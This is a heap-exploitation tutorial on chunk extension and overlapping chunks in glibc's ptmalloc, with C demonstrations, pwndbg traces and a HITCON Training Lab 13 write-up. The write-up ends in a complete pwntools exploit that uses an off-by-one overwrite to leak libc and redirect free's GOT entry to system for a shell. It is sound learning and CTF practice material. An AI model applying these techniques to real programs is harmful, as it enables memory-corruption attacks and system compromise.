---
title: "Chunk Extension and Overlapping Chunks"
description: ""
pubDatetime: 2026-02-09 21:37:16
tags: ["Heap Overflow","Heap","Chunk Extend and Overlapping"]
categories: ["Heap"]
---

## Overview

> Extending a chunk is a common way to make heap allocations overlap. It requires two things.

- The program has a heap vulnerability.
- The bug lets us change data in a chunk header.



## How ptmalloc navigates the heap

To see why chunk extension works, let’s look at the macros ptmalloc uses to manipulate chunks.

The first macros read the chunk size and locate the next chunk.

```c
/* Get size, ignoring use bits */
#define chunksize(p) (chunksize_nomask(p) & ~(SIZE_BITS))

/* Like chunksize, but do not mask SIZE_BITS.  */
#define chunksize_nomask(p) ((p)->mchunk_size)
```

The next chunk starts at the current address plus the current size.

Here’s how ptmalloc finds the preceding chunk.

```c
/* Size of the chunk below P.  Only valid if prev_inuse (P).  */
#define prev_size(p) ((p)->mchunk_prev_size)

/* Ptr to previous physical malloc_chunk.  Only valid if prev_inuse (P).  */
#define prev_chunk(p) ((mchunkptr)(((char *) (p)) - prev_size(p)))
```

It reads `malloc_chunk->prev_size` and subtracts that size from the current address.

To determine whether the current chunk is in use, ptmalloc does the following.

```c
#define inuse(p)
    ((((mchunkptr)(((char *) (p)) + chunksize(p)))->mchunk_size) & PREV_INUSE)
```

It looks at the `prev_inuse` bit in the next chunk, whose address depends on the current chunk’s size.

> For the reasoning behind this layout and more macros, see [CTF Wiki – Heap Data Structures](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/heap-structure/).

In other words, ptmalloc **uses the header to determine a chunk’s state and locate its neighbors**. Altering `size` or `prev_size` can make it step across one or more chunks and create overlapping allocations.


## Example
### Example 1 – Extending an allocated fastbin-sized chunk

- Changing the size of the first chunk gives us access to the contents of the second.
- **These examples use 64-bit binaries. The corresponding word offsets on 32-bit systems are 4 bytes instead of 8.**

```c
int main(void)
{
    void *ptr,*ptr1;

    ptr=malloc(0x10);// Allocate the first 0x10 bytes.
    malloc(0x10);// Allocate another 0x10 bytes.

    *(long long *)((long long)ptr-0x8)=0x41;// Change the first chunk's size field.

    free(ptr);
    ptr1=malloc(0x30);// The extended allocation covers the second chunk.
    return 0;
}
```

I used pwndbg to examine four stages. First I checked the layout after both calls to `malloc`. Next I watched the size of chunk 1 change to `0x41`. After `free`, the two chunks appeared as a single `0x40`-byte chunk. Finally, `malloc(0x30)` returned the combined region.

> I set breakpoints at `main+22` and `main+36` after the two allocations, `main+51` after the size change, `main+58` and `main+63` on either side of `free`, and `main+73` to inspect the combined allocation.

```bash
pwndbg> disassemble main
Dump of assembler code for function main:
   0x0000000000401156 <+0>:     endbr64
   0x000000000040115a <+4>:     push   rbp
   0x000000000040115b <+5>:     mov    rbp,rsp
   0x000000000040115e <+8>:     sub    rsp,0x10
   0x0000000000401162 <+12>:    mov    edi,0x10
   0x0000000000401167 <+17>:    call   0x401060 <malloc@plt>
   0x000000000040116c <+22>:    mov    QWORD PTR [rbp-0x8],rax
   0x0000000000401170 <+26>:    mov    edi,0x10
   0x0000000000401175 <+31>:    call   0x401060 <malloc@plt>
   0x000000000040117a <+36>:    mov    rax,QWORD PTR [rbp-0x8]
   0x000000000040117e <+40>:    sub    rax,0x8
   0x0000000000401182 <+44>:    mov    QWORD PTR [rax],0x41
   0x0000000000401189 <+51>:    mov    rax,QWORD PTR [rbp-0x8]
   0x000000000040118d <+55>:    mov    rdi,rax
   0x0000000000401190 <+58>:    call   0x401050 <free@plt>
   0x0000000000401195 <+63>:    mov    edi,0x30
   0x000000000040119a <+68>:    call   0x401060 <malloc@plt>
   0x000000000040119f <+73>:    mov    QWORD PTR [rbp-0x10],rax
   0x00000000004011a3 <+77>:    mov    eax,0x0
   0x00000000004011a8 <+82>:    leave
   0x00000000004011a9 <+83>:    ret
End of assembler dump.
pwndbg> b *main+22
Breakpoint 1 at 0x40116c: file main.c, line 7.
pwndbg> b *main+36
Breakpoint 2 at 0x40117a: file main.c, line 10.
pwndbg> b *main+51
Breakpoint 3 at 0x401189: file main.c, line 12.
pwndbg> b *main+58
Breakpoint 4 at 0x401190: file main.c, line 12.
pwndbg> b *main+63
Breakpoint 5 at 0x401195: file main.c, line 13.
pwndbg> b *main+73
Breakpoint 6 at 0x40119f: file main.c, line 13.
pwndbg>
```

> The trace includes an extra breakpoint. The `c` command resumes execution.

```bash
pwndbg> c
Continuing.

Breakpoint 2, main () at main.c:10
10          *(long long *)((long long)ptr-0x8)=0x41;// Change the first chunk's size field.
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────────────────────────────────────────
*RAX  0x4042c0 ◂— 0
 RBX  0
 RCX  0x21
 RDX  0
 RDI  0
*RSI  0x4042d0 ◂— 0
 R8   0x21001
*R9   0x4042c0 ◂— 0
 R10  0xfffffffffffff000
 R11  0x7ffff7e1ace0 (main_arena+96) —▸ 0x4042d0 ◂— 0
 R12  0x7fffffffdcf8 —▸ 0x7fffffffdfb5 ◂— 0x657a2f656d6f682f ('/home/ze')
 R13  0x401156 (main) ◂— endbr64
 R14  0x4030e8 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7ffff7ffd040 (_rtld_global) —▸ 0x7ffff7ffe2e0 ◂— 0
 RBP  0x7fffffffdbe0 ◂— 1
 RSP  0x7fffffffdbd0 {ptr1} ◂— 0x1000
*RIP  0x40117a (main+36) ◂— mov rax, qword ptr [rbp - 8]
──────────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────────────────────────────────────────
b+ 0x40116c <main+22>    mov    qword ptr [rbp - 8], rax     [{ptr}] <= 0x4042a0 ◂— 0
   0x401170 <main+26>    mov    edi, 0x10                    EDI => 0x10
   0x401175 <main+31>    call   malloc@plt                  <malloc@plt>

 ► 0x40117a <main+36>    mov    rax, qword ptr [rbp - 8]     RAX, [{ptr}] => 0x4042a0 ◂— 0
   0x40117e <main+40>    sub    rax, 8                       RAX => 0x404298 (0x4042a0 - 0x8)
   0x401182 <main+44>    mov    qword ptr [rax], 0x41        [0x404298] <= 0x41
b+ 0x401189 <main+51>    mov    rax, qword ptr [rbp - 8]     RAX, [{ptr}] => 0x4042a0 ◂— 0
   0x40118d <main+55>    mov    rdi, rax                     RDI => 0x4042a0 ◂— 0
b+ 0x401190 <main+58>    call   free@plt                    <free@plt>

b+ 0x401195 <main+63>    mov    edi, 0x30                    EDI => 0x30
   0x40119a <main+68>    call   malloc@plt                  <malloc@plt>
────────────────────────────────────────────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────────────────────────────────────────
In file: /home/zer0ptr/Pwn-Research/Heap-overflow-basic/Chunk_extend_overlapping/对inuse的fastbin进行extend/main.c:10
    5     void *ptr,*ptr1;
    6
    7     ptr=malloc(0x10);// Allocate the first 0x10 bytes.
    8     malloc(0x10);// Allocate another 0x10 bytes.
    9
 ► 10     *(long long *)((long long)ptr-0x8)=0x41;// Change the first chunk's size field.
   11
   12     free(ptr);
   13     ptr1=malloc(0x30);// The extended allocation covers the second chunk.
   14     return 0;
   15 }
────────────────────────────────────────────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffdbd0 {ptr1} ◂— 0x1000
01:0008│-008 0x7fffffffdbd8 {ptr} —▸ 0x4042a0 ◂— 0
02:0010│ rbp 0x7fffffffdbe0 ◂— 1
03:0018│+008 0x7fffffffdbe8 —▸ 0x7ffff7c29d90 (__libc_start_call_main+128) ◂— mov edi, eax
04:0020│+010 0x7fffffffdbf0 ◂— 0
05:0028│+018 0x7fffffffdbf8 —▸ 0x401156 (main) ◂— endbr64
06:0030│+020 0x7fffffffdc00 ◂— 0x1ffffdce0
07:0038│+028 0x7fffffffdc08 —▸ 0x7fffffffdcf8 —▸ 0x7fffffffdfb5 ◂— 0x657a2f656d6f682f ('/home/ze')
──────────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────────────────────────────────────────
 ► 0         0x40117a main+36
   1   0x7ffff7c29d90 __libc_start_call_main+128
   2   0x7ffff7c29e40 __libc_start_main+128
   3         0x401095 _start+37
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> x/10gx 0x4042a0
0x4042a0:       0x0000000000000000      0x0000000000000000
0x4042b0:       0x0000000000000000      0x0000000000000021
0x4042c0:       0x0000000000000000      0x0000000000000000
0x4042d0:       0x0000000000000000      0x0000000000020d31
0x4042e0:       0x0000000000000000      0x0000000000000000
pwndbg>
```

That’s the heap after the two allocations.

Next I set the size field of chunk 1 to `0x41`. The size includes the header and the user area. Here the combined size is `0x40`, with the low bit set. In a challenge, a heap overflow might cause this change.

```bash
pwndbg> n

Breakpoint 4, 0x0000000000401190 in main () at main.c:12
12          free(ptr);
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]──────────────────────────────────────────────────────────────────────
*RAX  0x4042a0 ◂— 0
 RBX  0
 RCX  0x21
 RDX  0
*RDI  0x4042a0 ◂— 0
 RSI  0x4042d0 ◂— 0
 R8   0x21001
 R9   0x4042c0 ◂— 0
 R10  0xfffffffffffff000
 R11  0x7ffff7e1ace0 (main_arena+96) —▸ 0x4042d0 ◂— 0
 R12  0x7fffffffdcf8 —▸ 0x7fffffffdfb5 ◂— 0x657a2f656d6f682f ('/home/ze')
 R13  0x401156 (main) ◂— endbr64
 R14  0x4030e8 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7ffff7ffd040 (_rtld_global) —▸ 0x7ffff7ffe2e0 ◂— 0
 RBP  0x7fffffffdbe0 ◂— 1
 RSP  0x7fffffffdbd0 {ptr1} ◂— 0x1000
*RIP  0x401190 (main+58) ◂— call free@plt
──────────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]───────────────────────────────────────────────────────────────────────────────
b+ 0x40117a <main+36>    mov    rax, qword ptr [rbp - 8]     RAX, [{ptr}] => 0x4042a0 ◂— 0
   0x40117e <main+40>    sub    rax, 8                       RAX => 0x404298 (0x4042a0 - 0x8)
   0x401182 <main+44>    mov    qword ptr [rax], 0x41        [0x404298] <= 0x41
b+ 0x401189 <main+51>    mov    rax, qword ptr [rbp - 8]     RAX, [{ptr}] => 0x4042a0 ◂— 0
   0x40118d <main+55>    mov    rdi, rax                     RDI => 0x4042a0 ◂— 0
 ► 0x401190 <main+58>    call   free@plt                    <free@plt>
        ptr: 0x4042a0 ◂— 0

b+ 0x401195 <main+63>    mov    edi, 0x30                    EDI => 0x30
   0x40119a <main+68>    call   malloc@plt                  <malloc@plt>

b+ 0x40119f <main+73>    mov    qword ptr [rbp - 0x10], rax
   0x4011a3 <main+77>    mov    eax, 0                          EAX => 0
   0x4011a8 <main+82>    leave
────────────────────────────────────────────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────────────────────────────────────────
In file: /home/zer0ptr/Pwn-Research/Heap-overflow-basic/Chunk_extend_overlapping/对inuse的fastbin进行extend/main.c:12
    7     ptr=malloc(0x10);// Allocate the first 0x10 bytes.
    8     malloc(0x10);// Allocate another 0x10 bytes.
    9
   10     *(long long *)((long long)ptr-0x8)=0x41;// Change the first chunk's size field.
   11
 ► 12     free(ptr);
   13     ptr1=malloc(0x30);// The extended allocation covers the second chunk.
   14     return 0;
   15 }
────────────────────────────────────────────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffdbd0 {ptr1} ◂— 0x1000
01:0008│-008 0x7fffffffdbd8 {ptr} —▸ 0x4042a0 ◂— 0
02:0010│ rbp 0x7fffffffdbe0 ◂— 1
03:0018│+008 0x7fffffffdbe8 —▸ 0x7ffff7c29d90 (__libc_start_call_main+128) ◂— mov edi, eax
04:0020│+010 0x7fffffffdbf0 ◂— 0
05:0028│+018 0x7fffffffdbf8 —▸ 0x401156 (main) ◂— endbr64
06:0030│+020 0x7fffffffdc00 ◂— 0x1ffffdce0
07:0038│+028 0x7fffffffdc08 —▸ 0x7fffffffdcf8 —▸ 0x7fffffffdfb5 ◂— 0x657a2f656d6f682f ('/home/ze')
──────────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────────────────────────────────────────
 ► 0         0x401190 main+58
   1   0x7ffff7c29d90 __libc_start_call_main+128
   2   0x7ffff7c29e40 __libc_start_main+128
   3         0x401095 _start+37
pwndbg> x/4gx 0x404290
0x404290:       0x0000000000000000      0x0000000000000041
0x4042a0:       0x0000000000000000      0x0000000000000000
```

> At `0x404290`, the header begins with `prev_size`. The next field is `size`, which changed in this example.

![Layout of the current chunk](./images/chunk_extend_overlapping/1.png)

After `free`, the allocator treats chunks 1 and 2 as a single free chunk of size `0x40`.

```bash
pwndbg> bins
tcachebins
0x40 [  1]: 0x4042a0 ◂— 0
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
```

The next `malloc(0x30)` returns a block covering both chunks. We can now access chunk 2 through chunk 1. These are **overlapping chunks**.



### Example 2 – Extending an allocated smallbin-sized chunk

In the allocator version discussed earlier, freed fastbin-sized chunks go into fast bins and larger ordinary chunks go into the unsorted bin. Here I request `0x80` bytes, compared with a default maximum fastbin payload of `0x70` in this example.

```c
// gcc -g test2.c -o test2
#include <stdio.h>

int main() {
    void *test, *test1;
    test = malloc(0x80); // Request 0x80 bytes for chunk 1.
    malloc(0x10); // Request 0x10 bytes for chunk 2.
    malloc(0x10); // Prevent consolidation with the top chunk.
    *(long*)((long)test-0x8) = 0xb1;
    free(test);
    test1 = malloc(0xa0);
}
```

A chunk outside the fastbin range can merge with the top chunk when freed if the two are adjacent. An extra allocation separates them.

Let’s inspect the layout in GDB.

```bash
pwndbg> b 9
Breakpoint 1 at 0x11a6: file main.c, line 9.
pwndbg> r
·········
────────────────────────────────────────────────────────────────────────────────────────
In file: /home/zer0ptr/Pwn-Research/Heap-overflow-basic/Chunk_extend_overlapping/对inuse的smallbin进行extend/main.c:9
    4 int main() {
    5     void *test, *test1;
    6     test = malloc(0x80); // Request 0x80 bytes for chunk 1.
    7     malloc(0x10); // Request 0x10 bytes for chunk 2.
    8     malloc(0x10); // Prevent consolidation with the top chunk.
 ►  9     *(long*)((long)test-0x8) = 0xb1;
   10     free(test);
   11     test1 = malloc(0xa0);
   12 }
·········
────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> i r rax
rax            0x555555559298      93824992252568
pwndbg> x/30gx 0x555555559298
0x555555559298: 0x00000000000000b1      0x0000000000000000
0x5555555592a8: 0x0000000000000000      0x0000000000000000
0x5555555592b8: 0x0000000000000000      0x0000000000000000
0x5555555592c8: 0x0000000000000000      0x0000000000000000
0x5555555592d8: 0x0000000000000000      0x0000000000000000
0x5555555592e8: 0x0000000000000000      0x0000000000000000
0x5555555592f8: 0x0000000000000000      0x0000000000000000
0x555555559308: 0x0000000000000000      0x0000000000000000
0x555555559318: 0x0000000000000000      0x0000000000000000
0x555555559328: 0x0000000000000021      0x0000000000000000
0x555555559338: 0x0000000000000000      0x0000000000000000
0x555555559348: 0x0000000000000021      0x0000000000000000
0x555555559358: 0x0000000000000000      0x0000000000000000
0x555555559368: 0x0000000000020ca1      0x0000000000000000
0x555555559378: 0x0000000000000000      0x0000000000000000
```

Here’s chunk 1.

```bash
0x555555559298: 0x00000000000000b1      0x0000000000000000
0x5555555592a8: 0x0000000000000000      0x0000000000000000
0x5555555592b8: 0x0000000000000000      0x0000000000000000
0x5555555592c8: 0x0000000000000000      0x0000000000000000
0x5555555592d8: 0x0000000000000000      0x0000000000000000
0x5555555592e8: 0x0000000000000000      0x0000000000000000
0x5555555592f8: 0x0000000000000000      0x0000000000000000
0x555555559308: 0x0000000000000000      0x0000000000000000
0x555555559318: 0x0000000000000000      0x0000000000000000
```

Here’s chunk 2.

```bash
0x555555559328: 0x0000000000000021      0x0000000000000000
0x555555559338: 0x0000000000000000      0x0000000000000000
```

Here’s the guard chunk. The top chunk is right below it in the dump.

```bash
0x555555559328: 0x0000000000000021      0x0000000000000000
0x555555559338: 0x0000000000000000      0x0000000000000000
```

Next I set a breakpoint at line 10 and ran `*(int *)((int)test-0x8) = 0xb1;`.

```bash
pwndbg> x/30gx 0x555555559298
0x555555559298: 0x00000000000000b1      0x0000000555555559
0x5555555592a8: 0xe1643fe79a375a5e      0x0000000000000000
0x5555555592b8: 0x0000000000000000      0x0000000000000000
0x5555555592c8: 0x0000000000000000      0x0000000000000000
0x5555555592d8: 0x0000000000000000      0x0000000000000000
0x5555555592e8: 0x0000000000000000      0x0000000000000000
0x5555555592f8: 0x0000000000000000      0x0000000000000000
0x555555559308: 0x0000000000000000      0x0000000000000000
0x555555559318: 0x0000000000000000      0x0000000000000000
0x555555559328: 0x0000000000000021      0x0000000000000000
0x555555559338: 0x0000000000000000      0x0000000000000000
0x555555559348: 0x0000000000000021      0x0000000000000000
0x555555559358: 0x0000000000000000      0x0000000000000000
0x555555559368: 0x0000000000020ca1      0x0000000000000000
0x555555559378: 0x0000000000000000      0x0000000000000000
pwndbg> bin
Ambiguous command "bin": binder, bins.
pwndbg> bins
tcachebins
0xb0 [  1]: 0x5555555592a0 ◂— 0
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg>
tcachebins
0xb0 [  1]: 0x5555555592a0 ◂— 0
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg>
```

The observed layout differed from the expected one. The `tcachebins` output suggests that the test system used a newer glibc version. The following screenshots show the behavior documented in the reference article.

![Chunk layout after changing the size field to 0xb1](./images/chunk_extend_overlapping/2.png)

As before, `*(int *)((int)test-0x8) = 0xb1;` changes the size of chunk 1, extending it from `0x90` to `0xb0` so that it covers chunk 2. The next breakpoint is at line 11, where chunk 1 is freed.

![Chunks and bins after freeing chunk 1](./images/chunk_extend_overlapping/3.png)

Why the unsorted bin? Two cases are relevant here.

- Splitting a larger chunk leaves a remainder larger than `MINSIZE`.
- A freed chunk is outside the fastbin range and does not border the top chunk.

This is the second case. The combined chunk exceeds the fastbin limit, and the guard keeps it away from the top chunk. The low bit of chunk 3’s size field is now clear, indicating that the preceding space is free. A subsequent request for `0xa0` bytes takes the combined block from the unsorted bin. Accesses through chunk 1 can now reach chunk 2.

### Example 3 – Extending a freed smallbin-sized chunk
```c
//gcc -g test3 -o test3
#include<stdio.h>
int main()
{
    void *test, *test1;
    test = malloc(0x80);// Request 0x80 bytes for chunk 1.
    malloc(0x10);// Request 0x10 bytes for chunk 2.
    free(test);// Free chunk 1 first so it enters the unsorted bin.
    *(long *)((long)test - 0x8) = 0xb1;
    test1 = malloc(0xa0);
}
```

The first two examples changed the size before freeing chunk 1. Here we free it first and change its size afterward. I started with a breakpoint at line 8, just after the allocations.

![Heap layout after allocation](./images/chunk_extend_overlapping/4.png)

Next I stopped at line 9, after the program freed chunk 1.

![Heap layout after freeing chunk 1](./images/chunk_extend_overlapping/5.png)

As expected, chunk 1 entered the unsorted bin. At the breakpoint on line 10, notice that the size change comes **after** `free`.

![Size field changed after free](./images/chunk_extend_overlapping/6.png)

The next allocation can return the combined region, giving access to chunk 2.

> The `0xa0`-byte request takes its chunk from the unsorted bin. The important detail is that a bin links chunk addresses. The allocator still reads the size from the chunk itself, which is why the second chunk is within reach.



### Example 4 – Extending over later chunks

This form of overlap is common in CTF challenges.

```c
#include <stdio.h>
int main()
{
    void *ptr,*ptr1;

    ptr=malloc(0x10);// Allocate chunk 1.
    malloc(0x10); // Request 0x10 bytes for chunk 2.
    malloc(0x10); // Request 0x10 bytes for chunk 3.
    malloc(0x10); // Request 0x10 bytes for chunk 4.
    *(int *)((int)ptr-0x8)=0x61;
    free(ptr);
    ptr1=malloc(0x50);
}
```

Here’s the initial layout with four allocations.

![](./images/chunk_extend_overlapping/7.png)

After I changed the first size field to `0x61` and freed the first chunk, everything inside the red box entered the fast bin as one block.

![](./images/chunk_extend_overlapping/8.png)

![](./images/chunk_extend_overlapping/9.png)

A new request for `0x50` bytes of payload then reused that block.

![](/images/chunk_extend_overlapping/10.png)

Once `malloc(0x50)` occupies the extended region, the inner `0x10`-byte allocations can still be freed and reused independently. The result is an overlap that can affect the fastbin list.



### Example 5 – Extending over earlier chunks

```c
#include <stdio.h>
int main(void)
{
    void *ptr1,*ptr2,*ptr3,*ptr4;
    ptr1=malloc(128);//smallbin1
    ptr2=malloc(0x10);//fastbin1
    ptr3=malloc(0x10);//fastbin2
    ptr4=malloc(128);//smallbin2
    malloc(0x10);// Keep the allocation separate from the top chunk.
    free(ptr1);
    *(int *)((long long)ptr4-0x8)=0x90;// Change prev_inuse.
    *(int *)((long long)ptr4-0x10)=0xd0;// Change prev_size.
    free(ptr4);// Unlink during backward consolidation.
    malloc(0x150);// Occupy the merged region.

}
```

The debugger did not display the heap in this run. The following description explains the expected behavior.

Start with five allocations and release `ptr1` into the unsorted bin. In `ptr4`, a clear `prev_inuse` bit marks the preceding chunk as free, and `prev_size` now spans the combined sizes of the first three chunks. Freeing `ptr4` triggers consolidation. The allocator uses unlink and treats the region from `ptr1` through `ptr4` as one chunk in the unsorted bin.

This example relies on the unlink operation during small-chunk consolidation. A changed `prev_size` lets the allocator step over several chunks and merge across them.

## Challenge

### HITCON Training Lab 13

[Challenge files](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/heap/chunk-extend-shrink/hitcontraning_lab13)

#### Binary information

```bash
# zer0ptr @ DESKTOP-FHEMUHT in ~/Pwn-Research/Heap-overflow-basic/Chunk_extend_overlapping/HITCON_Training_lab13 [15:58:02]
$ checksec heapcreator
[*] '/home/zer0ptr/Pwn-Research/Heap-overflow-basic/Chunk_extend_overlapping/HITCON_Training_lab13/heapcreator'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```



This dynamically linked 64-bit binary has stack canaries and NX enabled.

#### Program features

The program implements a simple heap manager. Each entry stores a size and a pointer to its contents. The menu offers four operations.

1. **Create.** Allocate the requested length and call `read` with that length. The length is unchecked. A negative value can lead to an arbitrarily long overflow if `malloc` succeeds. The program also leaves the input without a null terminator.
2. **Edit.** Read into the entry at the chosen index using its stored size. The read allows one extra byte, creating an **off-by-one bug**.
3. **Show.** Print the size and contents of the selected entry.
4. **Delete.** Free the selected entry and clear the pointer.

#### Solution

The solution has two main steps.

1. The extra byte overwrites the next chunk’s size field, changing its apparent size.
2. A request matching that size creates an overlap that lets the program change a key pointer.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
context.log_level = 'debug'
p = process("./heapcreator")
elf = ELF("./heapcreator")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

def create(size, content):
    p.recvuntil(b"choice :")
    p.sendline(b"1")
    p.recvuntil(b"Heap : ")
    p.sendline(str(size).encode())
    p.recvuntil(b"heap:")
    p.send(content)
def edit(idx, content):
    p.recvuntil(b"choice :")
    p.sendline(b"2")
    p.recvuntil(b"Index :")
    p.sendline(str(idx).encode())
    p.recvuntil(b"heap :")
    p.send(content)
def show(idx):
    p.recvuntil(b"choice :")
    p.sendline(b"3")
    p.recvuntil(b"Index :")
    p.sendline(str(idx).encode())
def free(idx):
    p.recvuntil(b"choice :")
    p.sendline(b"4")
    p.recvuntil(b"Index :")
    p.sendline(str(idx).encode())
def exit():
    p.recvuntil(b"choice :")
    p.sendline(b"5")

# off-by-one
create(0x18, b'a'*0x10)  # 0
create(0x10, b'b'*0x10)  # 1

edit(0, b"/bin/sh\x00".ljust(0x18, b'a') + b"\x41")
free(1)

# leak libc
free_got = elf.got['free']
create(0x30, b'a'*0x18 + p64(0x21) + p64(0x30) + p64(free_got))
show(1)
p.recvuntil(b"Content : ")

free_addr = u64(p.recv(6).ljust(8, b'\x00'))
log.info("free_addr:" + hex(free_addr))
libc_base = free_addr - libc.symbols['free']
log.info("libc_base:" + hex(libc_base))
system = libc_base + libc.symbols['system']
log.info("system:" + hex(system))

edit(1, p64(system))
# gdb.attach(p)
free(0)

p.interactive()
```

## References

- CTF-Wiki
	- [Chunk Extend and Overlapping](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/chunk-extend-overlapping/#5extendoverlapping)

- CSDN
	- [Chunk Extension and Overlap in Plain English](https://blog.csdn.net/qq_41202237/article/details/108320408)
	- [Extending and Overlapping Heap Chunks](https://blog.csdn.net/weixin_43921239/article/details/107841328)
	- [buuctf hitcontraining_heapcreator HITCON Trainging lab13](https://blog.csdn.net/weixin_45677731/article/details/107914807)

- Zhihu
	- [Heap Exploitation with Overlapping Chunks](https://zhuanlan.zhihu.com/p/61691650)
- CNBlogs
	- [M4x@10.0.0.55](https://www.cnblogs.com/WangAoBo/p/hitconTraining_wp.html#_label12)
	- [PWN-extend overlapping](https://www.cnblogs.com/Pocon/articles/19529104)
- Blogs
	- [Chunk Extension and Overlap](https://yun1ian.github.io/2024/10/28/Overlapping/)
	- [hitcon training lab13](https://pidanxu.github.io/2019/02/27/hitcon-training-lab13/index.html)
	- [chunk extend overlapping](https://zh-closure.github.io/2022/03/03/Extend-and-Overlapping/#2%E3%80%81%E5%AF%B9inuse%E7%9A%84smallbin%E8%BF%9B%E8%A1%8Cextend)

- Kanxue
	- [HITCON Trainging lab13 heapcreator](https://bbs.kanxue.com/thread-247110-1.htm)
